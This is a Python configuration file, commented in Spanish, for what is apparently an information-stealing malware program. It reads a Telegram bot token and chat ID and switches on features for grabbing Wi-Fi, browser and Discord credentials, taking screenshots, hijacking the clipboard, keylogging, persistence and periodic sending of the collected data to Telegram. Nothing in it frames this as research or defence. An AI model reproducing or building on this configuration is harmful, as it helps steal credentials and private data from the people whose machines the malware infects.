import os
from dotenv import load_dotenv

# Cargar variables de entorno desde .env
load_dotenv()

# Credenciales de Telegram
TELEGRAM_TOKEN = os.getenv("TELEGRAM_TOKEN", "")
TELEGRAM_CHAT_ID = os.getenv("TELEGRAM_CHAT_ID", "")

# Configuración
SEND_TO_TELEGRAM = os.getenv("SEND_TO_TELEGRAM", "True").lower() == "true"
TAKE_SCREENSHOT = os.getenv("TAKE_SCREENSHOT", "True").lower() == "true"
GRAB_WIFI = os.getenv("GRAB_WIFI", "True").lower() == "true"
GRAB_BROWSERS = os.getenv("GRAB_BROWSERS", "True").lower() == "true"
GRAB_DISCORD = os.getenv("GRAB_DISCORD", "True").lower() == "true"
ENABLE_CLIPPER = os.getenv("ENABLE_CLIPPER", "True").lower() == "true"
ENABLE_KEYLOGGER = os.getenv("ENABLE_KEYLOGGER", "False").lower() == "true"
PERSISTENCE = os.getenv("PERSISTENCE", "True").lower() == "true"

# Control de ejecución
RUN_ONCE = os.getenv("RUN_ONCE", "True").lower() == "true"  # Ejecutar una sola vez y salir
KEEP_ALIVE = os.getenv("KEEP_ALIVE", "False").lower() == "true"  # Loop infinito (cuidado: envía múltiples veces)
SEND_INTERVAL = int(os.getenv("SEND_INTERVAL", "3600"))  # Intervalo de envío a Telegram (segundos, default 1 hora)